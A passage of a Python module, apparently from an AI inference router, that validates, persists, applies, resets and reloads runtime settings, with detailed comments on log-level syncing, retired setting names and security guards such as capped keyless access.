    """
    wanted = list(names)
    if not wanted:
        return []
    factory = get_session_factory()
    dropped: list[str] = []
    async with factory() as session:
        rows = (await session.exec(select(Setting).where(Setting.key.in_(wanted)))).all()
        for row in rows:
            dropped.append(row.key)
            await session.delete(row)
        if dropped:
            await session.commit()
    return sorted(dropped)


def validate_log_level(value: Any) -> str:
    """The process's logging level, validated as a level name (#781).

    Python accepts five, and `logging_config.apply_log_level` used to be the only reader of this
    value with `getattr(logging, name.upper(), logging.INFO)` — a fallback that turned a typo into a
    silent INFO. Measured on the shipped build, `PUT {"log_level": "banana"}` answered `200` and the
    settings API reported `banana` as the effective level while the router logged at INFO; `debug`
    stored lowercase and still worked, only because the one place that read it happened to upper-case
    it. Stored as the canonical upper-case name so the settings read, the log line, and what the
    logger does are one spelling.
    """
    name = str(value or "").strip().upper()
    if name not in LEVEL_NAMES:
        raise ValueError(
            f"must be one of {'/'.join(LEVEL_NAMES)} (any case); got {value!r}"
        )
    return name


def _sync_log_level(actor_name: str = "the router") -> str:
    """Put the logging stack where the live `log_level` field says it is (#781).

    Called from every path that can move that field — a write, a per-key Reset, a whole-document
    Reset, and the boot load — because setting the field was never the whole job: the root logger and
    structlog's bound logger each hold their own level and neither used to be told. A no-op when the
    level is unchanged, so a save that restates the field does not write a log line about it.
    """
    wanted = str(getattr(get_settings(), "log_level", "") or "").strip().upper()
    current = logging.getLevelName(logging.getLogger().level)
    if wanted == current and wanted in LEVEL_NAMES:
        return current
    # Said before the move, not after: `apply_log_level` replaces structlog's configuration, and a
    # notice written afterwards would go out through the *new* one — invisible to a capture installed
    # at the level the caller was using, and confusingly attributed to the level that is arriving.
    get_logger("settings").info(
        # `log_level`, not `level`: structlog's own `add_log_level` processor writes the record's
        # level into `level` and overwrites anything of the same name here — which the first draft of
        # this test caught by reading `level: "info"` on a line about moving to DEBUG.
        "log_level_applied", log_level=wanted or "INFO", requested=wanted, actor=actor_name,
        previous_level=current if current in LEVEL_NAMES else None,
        note="the root logger and structlog's filter both move; before #781 neither was reachable "
             "from a settings write",
    )
    return apply_log_level(wanted)


async def load_runtime_settings() -> dict[str, Any]:
    """Apply every persisted override to the cached Settings instance; returns them."""
    log = get_logger("settings")
    overrides = await _read_rows()
    retired = overrides.pop(RETIRED_QUIET_NAME, None)
    switch = overrides.pop(RETIRED_QUEUE_SWITCH, None)
    factor = overrides.pop(RETIRED_QUEUE_FACTOR, None)
    slice_replies = overrides.pop(RETIRED_SLICE_REPLIES, None)
    forwarded = overrides.pop(RETIRED_TRUST_FORWARDED, None)
    slice_floor = overrides.pop(RETIRED_SLICE_FLOOR, None)
    settings = get_settings()
    applied: dict[str, Any] = {}
    for key, value in overrides.items():
        try:
            value = _coerce(key, value)
        except (ValueError, TypeError):
            log.warning("runtime_setting_invalid", key=key)
            continue
        setattr(settings, key, value)
        applied[key] = value
    if switch is not None:
        # No field to fold it into: the ladder the ruling wrote is neither of the two orders this
        # switch chose between, so the honest act is to say the name is gone and leave the value alone.
        log.info("setting_retired", key=RETIRED_QUEUE_SWITCH, value=switch, source="stored setting",
                 note="the queue now awards by SPEC-P1's one-rung ladder (#494); the switch has no "
                      "successor and its stored row is dropped")
    if factor is not None:
        # Same shape as the switch above: the bound that replaces this one (#342's per-key depth)
        # counts a different thing, so there is nothing to fold the number into.
        log.info("setting_retired", key=RETIRED_QUEUE_FACTOR, value=factor, source="stored setting",
                 note="the per-machine waiting cap is retired — SPEC-R1 (#393 comment 14939); refusal "
                      "now answers at queue_global_depth and at queue_per_key_depth, and this row is "
                      "dropped")
    if slice_replies is not None:
        # Nothing to fold either: #664 turned the two halves of the slice into an AND, so the reply
        # bound that remains (`conv_residency_min_replies`) is a minimum the run must be given,
        # not the maximum this one was. An operator who had tuned it down to shorten a machine's slices
        # has to learn the knob no longer shortens anything.
        log.info("setting_retired", key=RETIRED_SLICE_REPLIES, value=slice_replies,
                 source="stored setting",
                 note="the reply half of the residency slice is retired — #664: a run yields at "
                      "conv_residency_window_s AND conv_residency_min_replies replies, so no "
                      "reply count ends a run early, and this row is dropped")
    if forwarded is not None:
        # The same shape again, and the one retirement here that changes what a request log says: a
        # deployment that had the switch on was reading real caller addresses out of
        # `X-Forwarded-For`, and after this boot it reads the TCP peer again until its operator names
        # the proxy. Saying so at startup is the difference between "the log broke" and "the rule moved".
        log.info("setting_retired", key=RETIRED_TRUST_FORWARDED, value=forwarded,
                 source="stored setting",
                 note="believing X-Forwarded-For is retired — #443: the header is read only when the "
                      "connection came from an address listed in trusted_proxy_cidrs, and then from the "
                      "right of the chain; name your front proxy there, and this row is dropped")
    elif os.environ.get(env_var_name(RETIRED_TRUST_FORWARDED)):
        # The other door onto the same name. `Settings` has no field for it any more, so the variable
        # is inert — and an inert variable that used to do something is exactly what a boot line is for.
        log.info("setting_retired", key=RETIRED_TRUST_FORWARDED,
                 value=os.environ[env_var_name(RETIRED_TRUST_FORWARDED)],
                 source="environment variable",
                 note="this variable no longer configures anything — #443 replaced it with "
                      "trusted_proxy_cidrs (or BUNCHA_AI_TRUSTED_PROXY_CIDRS), which lists the proxies "
                      "whose forwarded chain this router believes")
    if retired is not None and QUIET_NAME_LIVE not in applied:
        # Only when the live name has no row of its own: an operator who has already saved the new knob
        # has answered the question, and the retired row must not answer it again underneath them.
        try:
            folded = _coerce(QUIET_NAME_LIVE, retired)
        except (ValueError, TypeError):
            log.warning("runtime_setting_invalid", key=RETIRED_QUIET_NAME)
        else:
            setattr(settings, QUIET_NAME_LIVE, folded)
            log.info("setting_name_retired", key=RETIRED_QUIET_NAME, renamed_to=QUIET_NAME_LIVE,
                     value=folded, source="stored setting",
                     note="rename the stored key; the retired name is no longer writable")
    elif getattr(settings, RETIRED_QUIET_NAME, None) is not None and QUIET_NAME_LIVE not in applied:
        # No stored row, but `config.get_settings` folded an environment variable of the retired name
        # into the live field. The same notice from the other path, so a deployment that tuned the window
        # under the old name learns the name moved whichever way it tuned it.
        log.info("setting_name_retired", key=RETIRED_QUIET_NAME, renamed_to=QUIET_NAME_LIVE,
                 value=getattr(settings, RETIRED_QUIET_NAME), source="boot environment",
                 note=f"rename BUNCHA_AI_{RETIRED_QUIET_NAME.upper()} to "
                      f"BUNCHA_AI_{QUIET_NAME_LIVE.upper()}")
    if slice_floor is not None and SLICE_FLOOR_LIVE not in applied:
        # #668's carry-over, and the reason it is a fold rather than a retirement: #664 left this value
        # meaning something (it is the minimum a run must be given), so a deployment that raised it to 6
        # has to boot on 6, not on the default. Only when the live name has no row of its own — an
        # operator who has already saved the new knob has answered the question, and the retired row
        # must not answer it again underneath them.
        try:
            folded = _coerce(SLICE_FLOOR_LIVE, slice_floor)
        except (ValueError, TypeError):
            log.warning("runtime_setting_invalid", key=RETIRED_SLICE_FLOOR)
        else:
            setattr(settings, SLICE_FLOOR_LIVE, folded)
            log.info("setting_name_retired", key=RETIRED_SLICE_FLOOR, renamed_to=SLICE_FLOOR_LIVE,
                     value=folded, source="stored setting",
                     note="the stored value carries over to the new name; the retired name is no "
                          "longer writable, and the page card is the new one")
    elif getattr(settings, RETIRED_SLICE_FLOOR, None) is not None and SLICE_FLOOR_LIVE not in applied:
        # The environment door, for the same reason the quiet-period rename has one: pydantic-settings
        # ignores a retired variable silently, so the boot line is the only notice a deployment gets
        # that the variable it still sets is being read as the new knob.
        log.info("setting_name_retired", key=RETIRED_SLICE_FLOOR, renamed_to=SLICE_FLOOR_LIVE,
                 value=getattr(settings, RETIRED_SLICE_FLOOR), source="boot environment",
                 note=f"rename BUNCHA_AI_{RETIRED_SLICE_FLOOR.upper()} to "
                      f"BUNCHA_AI_{SLICE_FLOOR_LIVE.upper()}")
    if overrides.get(ANON_KEY) and not anonymous_access_allowed(settings):
        # The pair rule applied to a persisted pair (#208): a database written by an older release,
        # a direct edit, or a partial config import can hold "on" beside an uncapped bucket. The
        # row is left alone — the operator's intent is not silently rewritten — but this process
        # will not serve keyless traffic until the cap is back, and it says so on every boot.
        setattr(settings, ANON_KEY, False)
        applied[ANON_KEY] = False
        log.warning(
            "anonymous_access_left_off",
            reason=f"{ANON_GUARD_KEY} is 0, so keyless traffic would be unlimited per address",
        )
    if applied:
        log.info("runtime_settings_loaded", count=len(applied))
    # #860: the four notices above end "this row is dropped", and until now nothing dropped it — the
    # name was popped out of this call's in-memory map and the row stayed in the table, so the notice
    # repeated on every boot and `get_runtime_overrides` kept handing the dead key to the Settings
    # page's override map, `GET /admin/api/v1/config` and the next export. Deleted here, after the
    # lines have carried the value out, so the sentence means what it says and the next boot is quiet.
    dropped = await _drop_withdrawn_rows(WITHDRAWN_SETTING_NAMES)
    if dropped:
        log.info("setting_rows_deleted", keys=dropped,
                 note="rows stored under withdrawn setting names; each was announced above and "
                      "applies to nothing")
    # #277: the switch can arrive from the environment rather than from a write, and rows stored
    # while it said `true` are still dialable. Startup is the other place it has to be enforced —
    # restarting with the guard off must not leave a fleet of loopback engines routing, or the
    # deployment.md promise is true only until the next restart. All keys are passed so this runs
    # whatever the overrides contain; the hook reads the switch's value, not the document.
    await _reconcile_engine_guard(list(RUNTIME_SETTINGS), "the router at startup", None)
    # #781: the startup order used to be `configure_logging()` → `load_runtime_settings()`, so a
    # stored level was read after the logger had already been fixed at the environment value and was
    # never applied. The boot load now moves the logging stack to whatever the rows say.
    _sync_log_level()
    return applied


async def get_runtime_overrides() -> dict[str, Any]:
    """Every stored override, under one rule: a row this router will not apply is not an override.

    A value an older build wrote can still be one the cast refuses today. A `NaN` in a float setting is
    the measured case (#666): it survives a restart, `load_runtime_settings` skips it with a warning,
    and it then went on breaking everything that *read* the rows. `GET /admin/api/v1/config` died
    encoding it (Starlette will not emit `NaN`, so the operator's backup route answered 500), the
    Settings page put `value="nan"` into a number field while the live setting was its default, and the
    API's override map printed `null`. Three views of one number, none matching the others, and the
    operator could not clear it from the page because blanking a numeric field is refused too.

    So the rows are read through the same test the boot path uses. Only the *refused* value is dropped
    — the value returned is the stored one, never the coerced form, so nothing this function reports
    has been normalised behind the caller's back. What is dropped is not hidden: boot logs
    `runtime_setting_invalid` naming the key, which is where a bad row is reported today.
    """
    rows = await _read_rows()
    out: dict[str, Any] = {}
    for key, value in rows.items():
        if key in RUNTIME_SETTINGS:
            try:
                _coerce(key, value)
            except (ValueError, TypeError):
                continue
        out[key] = value
    return out


def retire_built_clients(*keys: str) -> None:
    """Retire the live objects a settings write has just made stale (#529's third obstacle).

    Most settings are read where they are used, so updating the cached `get_settings()` instance is the
    whole job. The keys in `config.TRANSPORT_CONSTRUCTION_SETTINGS` are the exception: they are read
    once, when an outbound client is built, and are then baked into a client this process reuses per
    server, so the edit has to say "anything built from the old value is retired". Building a client per
    dispatch attempt made the difference invisible; this is #432's freshness property kept by a counter
    instead of by a construction.

    Every door that moves a runtime setting reaches the counter through here, which is the point of the
    helper: the two per-key doors below write the live instance themselves — the config importer, which
    skips a refused key and keeps going, and the Settings page's per-key Reset — and a door that bumped
    only in `apply_runtime_settings` would be a settings edit that never reached a live client until the
    process restarted. Called **after** the live value moves, never before (see
    `config.bump_runtime_revision`).

    Public because the rule is about doors, not about modules: `tests/sim_fleet.py::patched_settings` is a
    fifth door, a test one, that writes the same cached instance directly — and a design proof that
    tightens `upstream_read_timeout` that way has to reach a live client exactly as the Settings page does.
    #529's own long-set run is what found the helper standing outside the funnel it exists to protect.
    """
    if set(keys) & TRANSPORT_CONSTRUCTION_SETTINGS:
        bump_runtime_revision()


async def set_runtime_setting(
    key: str, value: Any, *, actor_name: str = "the router", guard_reports: list[Any] | None = None
) -> Any:
    """Validate, persist, and apply one override. Raises KeyError/ValueError on bad input.

    A `SettingPolicyError` — the #208 pair rule — is a `ValueError`, so every caller that already
    refuses bad input refuses this too; the web page and the REST API surface its message. Whole
    documents go through `apply_runtime_settings` instead (#259); this stays for the surfaces that
    genuinely act on one key — the config importer, which skips a refused key and keeps going.

    Writing ``allow_private_engine_urls`` through here also reconciles the stored rows (#277): the
    importer is a path that can turn the switch off, so it gets the same cascade as the page.
    """
    if key not in RUNTIME_SETTINGS:
        raise UnknownSettingError(key)
    value = _coerce(key, value)
    _pair_rule(key, value)
    stored = stored_credential(key, value)
    factory = get_session_factory()
    async with factory() as session:
        row = await session.get(Setting, key)
        if row is None:
            row = Setting(key=key, value_json=json.dumps(stored))
        else:
            row.value_json = json.dumps(stored)
        session.add(row)
        await session.commit()
    setattr(get_settings(), key, stored)
    await _reconcile_engine_guard([key], actor_name, guard_reports)
    if key == "log_level":
        _sync_log_level(actor_name)
    retire_built_clients(key)
    return stored


async def clear_runtime_setting(
    key: str, *, actor_name: str = "the router", guard_reports: list[Any] | None = None
) -> None:
    """Delete one override and restore that field on the cached instance to its env default.

    The default is checked against the pair rule too (#208): an environment that sets the
    keyless-address cap to 0 would otherwise un-pair the two keys by *removing* an override.
    Removing the private-engine URL override restores the environment's value, which may be the
    stricter one, so this path reconciles too (#277) — a Reset that puts the guard back has to
    close the URLs the override was holding open.
    """
    if key not in RUNTIME_SETTINGS:
        raise UnknownSettingError(key)
    restored = getattr(Settings(), key)
    _pair_rule(key, restored)
    factory = get_session_factory()
    async with factory() as session:
        row = await session.get(Setting, key)
        if row is not None:
            await session.delete(row)
            await session.commit()
    setattr(get_settings(), key, getattr(Settings(), key))
    await _reconcile_engine_guard([key], actor_name, guard_reports)
    if key == "log_level":
        # The per-key Reset: back to the environment's level, which is what the field now holds
        # again (#781). Same call as the write path; `_sync_log_level` reads the live field.
        _sync_log_level(actor_name)
    # Removing an override is as much a construction-time edit as writing one: the field now holds the
    # environment's timeout, and a client built under the override is stale either way (#529).
    retire_built_clients(key)


async def apply_runtime_settings(
    values: dict[str, Any],
    *,
    clear_when_default: bool = False,
    actor_name: str = "the router",
    guard_reports: list[Any] | None = None,
) -> dict[str, str]:
    """Validate a whole settings document, then write it and apply it. Returns the keys that moved.

    Atomicity is the point (#259). The REST route and the Settings page used to walk the document key
    by key and apply each key as they validated it, so a payload refused on a *later* key left the
    earlier ones persisted and live while answering that the write failed: an operator who mistyped one
    key name ended up with keyless inference switched on, and a caller told "keyless access needs an
    address cap beside it" ended up with the cap deleted. Both are security knobs, and every page,
    script and operator already reads a non-2xx settings write as "nothing changed".

    Here every key is coerced and every pair rule is run against one merged view first, all rows are
    written in a single transaction, and the live settings object is updated only after that commit —
    so a refusal, including a database error part-way through, moves nothing.

    The returned dictionary holds **only the keys whose stored value moved** (#372): the Settings page
    posts its whole document, and a save aimed at the instance name restates 97 values that were
    already right. Those restated keys are validated and left untouched — no row, no fresh credential
    envelope, no #277 guard pass — and a caller that reports the write has to report the moved ones.

    ``clear_when_default`` is the Settings page's rule (see `_stage`); the REST API keeps `null` as the
    only way to drop an override (#121).

    ``actor_name`` is who this write is credited to in #277's guard log lines and notifications —
    the person reading those needs a name, not a bare "the router". ``guard_reports`` collects the
    report for the page's flash; see `_reconcile_engine_guard`.
    """
    staged = _stage(values, clear_when_default=clear_when_default)
    # A credential is encrypted once per write, not once per target: the Setting row and the live
    # field must hold the same envelope, and two `encrypt_credential` calls of the same plaintext
    # produce different ciphertext (#247's Fernet token carries a fresh IV), which would leave the
    # page reading one row and the provider dialling another.
    persisted = {key: stored_credential(key, value) for key, value in staged.items()
                 if value is not _NO_OVERRIDE}
    # #372: the Settings page posts its whole document, so almost every key in a save aimed at one
    # field already holds exactly that value. Only the keys that actually move are written, applied
    # and reported — everything else is restated, and re-writing a restated value re-created its row,
    # re-encrypted its credential and re-ran #277's guard for it. Validation above is unchanged: the
    # document is still refused as a whole (#259) and the pair rules still see the merged result (#208).
    stored = await _read_rows()
    moved = {key: value for key, value in staged.items()
             if _moved(key, value, persisted.get(key, _NO_OVERRIDE), stored)}
    if moved:
        factory = get_session_factory()
        async with factory() as session:
            for key, value in moved.items():
                row = await session.get(Setting, key)
                if value is _NO_OVERRIDE:
                    if row is not None:
                        await session.delete(row)
                    continue
                if row is None:
                    row = Setting(key=key, value_json=json.dumps(persisted[key]))
                else:
                    row.value_json = json.dumps(persisted[key])
                session.add(row)
            await session.commit()

        settings = get_settings()
        env = Settings()
        for key, value in moved.items():
            setattr(settings, key, getattr(env, key) if value is _NO_OVERRIDE else persisted[key])

    # After the live values, never before: the guard's whole answer is "what does the switch say
    # now", and reconciling against the pre-write value would stop or release the wrong rows while
    # reporting the write as the cause. Only the keys this write actually moved are asked (#372):
    # a save aimed at the instance name restates the switch on the page, and reconciling the whole
    # fleet for that logged and notified servers nobody touched.
    await _reconcile_engine_guard(moved.keys(), actor_name, guard_reports)
    if "log_level" in moved:
        # The Settings page and `PUT /settings` both land here, so this is the write door the docs
        # always implied: saving the level moves the logger with it (#781).
        _sync_log_level(actor_name)
    # #529's third obstacle, and the same call the two per-key doors make: a document that moves a
    # construction-time timeout retires every outbound client built from the old one, so the next
    # dispatch rebuilds it. Bumping unconditionally would also be correct, and would rebuild a fleet's
    # worth of pools every time an operator renamed a server-visible string.
    retire_built_clients(*moved)

    # Only the keys that moved are reported, because that is what the caller can honestly say about
    # the write (#372). `persisted` covers the rest of the document: validation and encryption ran for
    # every posted key, so a restated key stays exactly where it was.
    return {key: ("cleared" if value is _NO_OVERRIDE else "set") for key, value in moved.items()}


async def reset_runtime_settings(
    *, actor_name: str = "the router", guard_reports: list[Any] | None = None
) -> None:
    """Delete all overrides and restore the cached instance to env/default values.

    #277's guard runs afterwards: resetting everything resets the private-engine URL switch with
    it, and if the environment says private engines are not allowed the stored rows have to leave
    rotation as surely as if the operator had typed `false` into the form.
    """
    factory = get_session_factory()
    async with factory() as session:
        for row in (await session.exec(select(Setting))).all():
            await session.delete(row)
        await session.commit()
    fresh = Settings()
    settings = get_settings()
    for key in RUNTIME_SETTINGS:
        setattr(settings, key, getattr(fresh, key))
    await _reconcile_engine_guard(RUNTIME_SETTINGS.keys(), actor_name, guard_reports)
    _sync_log_level(actor_name)  # a Reset restores the environment's level too (#781)
    # Unconditional, unlike the keyed check in `apply_runtime_settings`: a Reset moves every runtime
    # setting, so whatever an outbound client was built from is now the environment's value (#529).
    bump_runtime_revision()


async def reload_runtime_settings_from_rows(*, reason: str) -> dict[str, Any]:
    """Move the live settings object to exactly what the rows say now, including the keys they lost.

    The reload door for another worker's write (#1176 stage 2, called from `settings_epoch.py`). It is
    not `load_runtime_settings()`, and the difference is the whole reason for a second function: that
    one applies the rows it finds and never reaches for a field whose row is absent, which is right at
    boot — the field then still holds the environment's value — and wrong on a reload, where the row
    that vanished since this process last read them was deleted by *another* worker through
    `clear_runtime_setting` or `reset_runtime_settings`. That worker restored its own field to the
    environment; this one would keep the override it removed, which is #985 §1's staleness in its worst
    shape (a security knob turned off on one process still on on the other).

    So the whole document is read: every runtime key takes its row's value, and every runtime key with
    no row goes back to a fresh `Settings()`'s value — the same env default the two Reset doors use
    above. #208's pair rule and #277's engine guard are then enforced from the live values, and
    #529's revision is bumped only when a construction-time key actually moved, exactly as the write
    doors do it.

    Only the keys that moved are reported and acted on, for #372's reason: a worker whose tick found an
    epoch that had moved for one timeout must not retire a fleet's outbound pools for the other 125
    fields it re-applied unchanged. Names outside the runtime registry are ignored — the retired-name
    fold and #860's row deletion belong to boot, where a row a previous release stored is read once and
    said out loud, and neither belongs on a tick that runs every two seconds.
    """
    log = get_logger("settings")
    rows = await _read_rows()
    settings = get_settings()
    env = Settings()
    moved: dict[str, Any] = {}
    for key in RUNTIME_SETTINGS:
        if key in rows:
            try:
                value = _coerce(key, rows[key])
            except (ValueError, TypeError):
                log.warning("runtime_setting_invalid", key=key)
                continue
        else:
            value = getattr(env, key)
        if getattr(settings, key, None) != value:
            setattr(settings, key, value)
            moved[key] = value
    # The pair rule re-checked against what this process now holds (#208). A write door cannot persist
    # an unpaired pair, but this one can: an env that caps keyless traffic at 0 alongside a stored
    # `allow_anonymous_access` row reaches here as it reaches boot, and a process serving keyless
    # traffic without a cap is the failure the rule exists for whatever wrote it.
    if getattr(settings, ANON_KEY, False) and not anonymous_access_allowed(settings):
        setattr(settings, ANON_KEY, False)
        moved[ANON_KEY] = False
        log.warning(
            "anonymous_access_left_off",
            reason=f"{ANON_GUARD_KEY} is 0, so keyless traffic would be unlimited per address",
        )
    if moved:
        await _reconcile_engine_guard(moved.keys(), reason, None)
        if "log_level" in moved:
            _sync_log_level(reason)
        retire_built_clients(*moved)
        log.info("runtime_settings_reloaded", count=len(moved), source=reason)
    return moved
